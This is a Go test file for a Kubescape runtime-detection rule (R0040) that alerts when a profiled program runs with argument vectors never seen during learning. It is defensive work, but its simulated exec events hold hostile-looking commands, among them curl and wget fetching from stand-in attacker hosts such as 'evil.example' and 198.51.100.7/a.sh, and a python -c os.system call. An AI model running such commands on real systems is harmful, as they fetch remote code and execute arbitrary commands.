package r0040unexpectedprocessarguments

import (
	"testing"
	"time"

	"github.com/kubescape/node-agent/pkg/ebpf/events"

	"github.com/goradd/maps"
	"github.com/kubescape/node-agent/pkg/config"
	"github.com/kubescape/node-agent/pkg/objectcache"
	"github.com/kubescape/storage/pkg/apis/softwarecomposition/v1beta1"

	objectcachev1 "github.com/kubescape/node-agent/pkg/objectcache/v1"
	celengine "github.com/kubescape/node-agent/pkg/rulemanager/cel"
	"github.com/kubescape/node-agent/pkg/rulemanager/cel/libraries/cache"
	"github.com/kubescape/node-agent/pkg/utils"
	"github.com/kubescape/rulelibrary/pkg/common"
)

// recordedExecs is the learned baseline shared by the tests. Each path was
// observed during learning with exactly one argv vector: curl, python3.11 and
// pip3.11 are watched programs, readlink is a profiled program outside the
// watched set. R0040 must stay silent when a recorded vector is replayed and
// fire when a watched program runs with any other argv.
func recordedExecs() []v1beta1.ExecCalls {
	return []v1beta1.ExecCalls{
		{Path: "/usr/bin/curl", Args: []string{"/usr/bin/curl", "--fail", "https://api.internal/health"}},
		{Path: "/usr/bin/readlink", Args: []string{"/usr/bin/readlink", "-f", "/proc/self/exe"}},
		{Path: "/usr/local/bin/python3.11", Args: []string{"python3.11", "/app/main.py"}},
		{Path: "/usr/local/bin/pip3.11", Args: []string{"pip3.11", "list"}},
	}
}

// evaluate runs the rule expression against one exec event.
func evaluate(t *testing.T, comm, exePath string, args []string) bool {
	t.Helper()
	ruleSpec, err := common.LoadRuleFromYAML("unexpected-process-arguments.yaml")
	if err != nil {
		t.Fatalf("Failed to load rule: %v", err)
	}
	celEngine, err := celengine.NewCEL(newObjCacheWithProfile(), config.Config{
		CelConfigCache: cache.FunctionCacheConfig{
			MaxSize: 1000,
			TTL:     1 * time.Microsecond,
		},
	})
	if err != nil {
		t.Fatalf("Failed to create CEL engine: %v", err)
	}
	e := &utils.StructEvent{
		Args:        args,
		Comm:        comm,
		Container:   "test",
		ContainerID: "test",
		EventType:   utils.ExecveEventType,
		ExePath:     exePath,
		Pcomm:       "bash",
		Pid:         1234,
	}
	time.Sleep(1 * time.Millisecond)
	triggered, err := celEngine.EvaluateRule(&events.EnrichedEvent{Event: e}, ruleSpec.Rules[0].Expressions.RuleExpression)
	if err != nil {
		t.Fatalf("Failed to evaluate rule: %v", err)
	}
	return triggered
}

// TestR0040WatchedProgramsOnly pins the comm gate: a profiled program outside
// the watched set stays silent with new arguments, and a versioned
// interpreter name is watched.
func TestR0040WatchedProgramsOnly(t *testing.T) {
	if evaluate(t, "readlink", "/usr/bin/readlink", []string{"/usr/bin/readlink", "-f", "/proc/4242/exe"}) {
		t.Errorf("readlink is not a watched program; new arguments must not fire")
	}
	if !evaluate(t, "python3.11", "/usr/local/bin/python3.11", []string{"python3.11", "-c", "import os; os.system('id')"}) {
		t.Errorf("python3.11 matches the interpreter pattern; new arguments must fire")
	}
	if !evaluate(t, "pip3.11", "/usr/local/bin/pip3.11", []string{"pip3.11", "install", "requests"}) {
		t.Errorf("pip3.11 matches the versioned pip pattern; new arguments must fire")
	}
	if evaluate(t, "python3.11", "/usr/local/bin/python3.11", []string{"python3.11", "/app/main.py"}) {
		t.Errorf("python3.11 with its recorded argv must stay silent")
	}
}

// TestR0040UniqueIDNormalizesDigits pins the digit normalization: each run of
// up to 16 digits becomes one '#', so argvs that differ only in numbers share a
// unique id, and other characters are kept.
func TestR0040UniqueIDNormalizesDigits(t *testing.T) {
	ruleSpec, err := common.LoadRuleFromYAML("unexpected-process-arguments.yaml")
	if err != nil {
		t.Fatalf("Failed to load rule: %v", err)
	}
	celEngine, err := celengine.NewCEL(newObjCacheWithProfile(), config.Config{
		CelConfigCache: cache.FunctionCacheConfig{
			MaxSize: 1000,
			TTL:     1 * time.Microsecond,
		},
	})
	if err != nil {
		t.Fatalf("Failed to create CEL engine: %v", err)
	}
	uid := func(args []string) string {
		e := &utils.StructEvent{
			Args:        args,
			Comm:        "sh",
			Container:   "test",
			ContainerID: "test",
			EventType:   utils.ExecveEventType,
			ExePath:     "/bin/sh",
			Pid:         1234,
		}
		v, err := celEngine.EvaluateExpression(&events.EnrichedEvent{Event: e}, ruleSpec.Rules[0].Expressions.UniqueID)
		if err != nil {
			t.Fatalf("Failed to evaluate unique id: %v", err)
		}
		return v
	}
	a := uid([]string{"/bin/sh", "-c", "readlink -f /proc/1073868/exe"})
	b := uid([]string{"/bin/sh", "-c", "readlink -f /proc/52/exe"})
	if a != "sh_/bin/sh_/bin/sh -c readlink -f /proc/#/exe" {
		t.Fatalf("Unique id evaluation failed: %q", a)
	}
	if b != a {
		t.Fatalf("argvs differing only in a number must share a unique id: %q vs %q", a, b)
	}
	if c := uid([]string{"/bin/sh", "-c", "id"}); c == a {
		t.Fatalf("different commands must not share a unique id: %q", c)
	}
	// Letters are kept: hex IDs that differ only in letters stay distinct.
	h1 := uid([]string{"/bin/sh", "-c", "rm /tmp/job-deadbeef"})
	h2 := uid([]string{"/bin/sh", "-c", "rm /tmp/job-cafef00d"})
	if h1 != "sh_/bin/sh_/bin/sh -c rm /tmp/job-deadbeef" || h1 == h2 {
		t.Fatalf("letters must be kept in the unique id: %q vs %q", h1, h2)
	}
}

func newObjCacheWithProfile() *objectcachev1.RuleObjectCacheMock {
	objCache := &objectcachev1.RuleObjectCacheMock{
		ContainerIDToSharedData: maps.NewSafeMap[string, *objectcache.WatchedContainerData](),
	}
	objCache.SetSharedContainerData("test", &objectcache.WatchedContainerData{
		ContainerType: objectcache.Container,
		ContainerInfos: map[objectcache.ContainerType][]objectcache.ContainerInfo{
			objectcache.Container: {
				{Name: "test"},
			},
		},
	})

	profile := &v1beta1.ContainerProfile{Spec: v1beta1.ContainerProfileSpec{
		Execs: recordedExecs(),
	}}
	objCache.SetContainerProfile(profile)
	return objCache
}

// TestR0040UnexpectedProcessArguments pins the core behavior: a known,
// allowed binary fires only when its argv vector was never recorded.
func TestR0040UnexpectedProcessArguments(t *testing.T) {
	ruleSpec, err := common.LoadRuleFromYAML("unexpected-process-arguments.yaml")
	if err != nil {
		t.Fatalf("Failed to load rule: %v", err)
	}

	tests := []struct {
		name          string
		args          []string
		expectTrigger bool
		description   string
	}{
		{
			name:          "matching argv stays silent",
			args:          []string{"/usr/bin/curl", "--fail", "https://api.internal/health"},
			expectTrigger: false,
			description:   "argv matches the only recorded vector for an allowed path — no alert",
		},
		{
			name:          "unexpected argv fires",
			args:          []string{"/usr/bin/curl", "https://evil.example/x"},
			expectTrigger: true,
			description:   "path /usr/bin/curl is allowed, but this argv was never recorded — must fire",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			e := &utils.StructEvent{
				Args:        tt.args,
				Comm:        "curl",
				Container:   "test",
				ContainerID: "test",
				EventType:   utils.ExecveEventType,
				ExePath:     "/usr/bin/curl",
				Pcomm:       "bash",
				Pid:         1234,
			}

			objCache := newObjCacheWithProfile()

			celEngine, err := celengine.NewCEL(objCache, config.Config{
				CelConfigCache: cache.FunctionCacheConfig{
					MaxSize: 1000,
					TTL:     1 * time.Microsecond,
				},
			})
			if err != nil {
				t.Fatalf("Failed to create CEL engine: %v", err)
			}

			enrichedEvent := &events.EnrichedEvent{Event: e}

			// Sleep to ensure any cache from prior runs is expired.
			time.Sleep(1 * time.Millisecond)

			triggered, err := celEngine.EvaluateRule(enrichedEvent, ruleSpec.Rules[0].Expressions.RuleExpression)
			if err != nil {
				t.Fatalf("Failed to evaluate rule: %v", err)
			}
			if triggered != tt.expectTrigger {
				t.Errorf("expected trigger=%v, got trigger=%v. %s", tt.expectTrigger, triggered, tt.description)
			}
		})
	}
}

// TestR0040UnknownPathStaysSilent verifies the R0001/R0040 boundary: when the
// path itself is not in the profile, R0040 does not fire (that is R0001's job).
func TestR0040UnknownPathStaysSilent(t *testing.T) {
	ruleSpec, err := common.LoadRuleFromYAML("unexpected-process-arguments.yaml")
	if err != nil {
		t.Fatalf("Failed to load rule: %v", err)
	}

	e := &utils.StructEvent{
		Args:        []string{"/usr/bin/wget", "-qO-", "http://198.51.100.7/a.sh"},
		Comm:        "wget",
		Container:   "test",
		ContainerID: "test",
		EventType:   utils.ExecveEventType,
		ExePath:     "/usr/bin/wget",
		Pcomm:       "bash",
		Pid:         1234,
	}

	objCache := newObjCacheWithProfile()

	celEngine, err := celengine.NewCEL(objCache, config.Config{
		CelConfigCache: cache.FunctionCacheConfig{
			MaxSize: 1000,
			TTL:     1 * time.Microsecond,
		},
	})
	if err != nil {
		t.Fatalf("Failed to create CEL engine: %v", err)
	}

	enrichedEvent := &events.EnrichedEvent{Event: e}
	time.Sleep(1 * time.Millisecond)

	triggered, err := celEngine.EvaluateRule(enrichedEvent, ruleSpec.Rules[0].Expressions.RuleExpression)
	if err != nil {
		t.Fatalf("Failed to evaluate rule: %v", err)
	}
	if triggered {
		t.Errorf("R0040 must stay silent for an unknown path (/usr/bin/wget is watched but not profiled); that case belongs to R0001")
	}
}

// TestR0040MessageAndUniqueID pins the rendered message and unique id.
func TestR0040MessageAndUniqueID(t *testing.T) {
	ruleSpec, err := common.LoadRuleFromYAML("unexpected-process-arguments.yaml")
	if err != nil {
		t.Fatalf("Failed to load rule: %v", err)
	}

	e := &utils.StructEvent{
		Args:        []string{"/usr/bin/curl", "https://evil.example/x"},
		Comm:        "curl",
		Container:   "test",
		ContainerID: "test",
		EventType:   utils.ExecveEventType,
		ExePath:     "/usr/bin/curl",
		Pcomm:       "bash",
		Pid:         1234,
	}

	objCache := newObjCacheWithProfile()

	celEngine, err := celengine.NewCEL(objCache, config.Config{
		CelConfigCache: cache.FunctionCacheConfig{
			MaxSize: 1000,
			TTL:     1 * time.Microsecond,
		},
	})
	if err != nil {
		t.Fatalf("Failed to create CEL engine: %v", err)
	}

	enrichedEvent := &events.EnrichedEvent{Event: e}

	message, err := celEngine.EvaluateExpression(enrichedEvent, ruleSpec.Rules[0].Expressions.Message)
	if err != nil {
		t.Fatalf("Failed to evaluate message: %v", err)
	}
	if message != "Unexpected process arguments: curl with PID 1234 argv=/usr/bin/curl https://evil.example/x" {
		t.Fatalf("Message evaluation failed: %q", message)
	}

	uniqueId, err := celEngine.EvaluateExpression(enrichedEvent, ruleSpec.Rules[0].Expressions.UniqueID)
	if err != nil {
		t.Fatalf("Failed to evaluate unique id: %v", err)
	}
	if uniqueId != "curl_/usr/bin/curl_/usr/bin/curl https://evil.example/x" {
		t.Fatalf("Unique id evaluation failed: %q", uniqueId)
	}
}
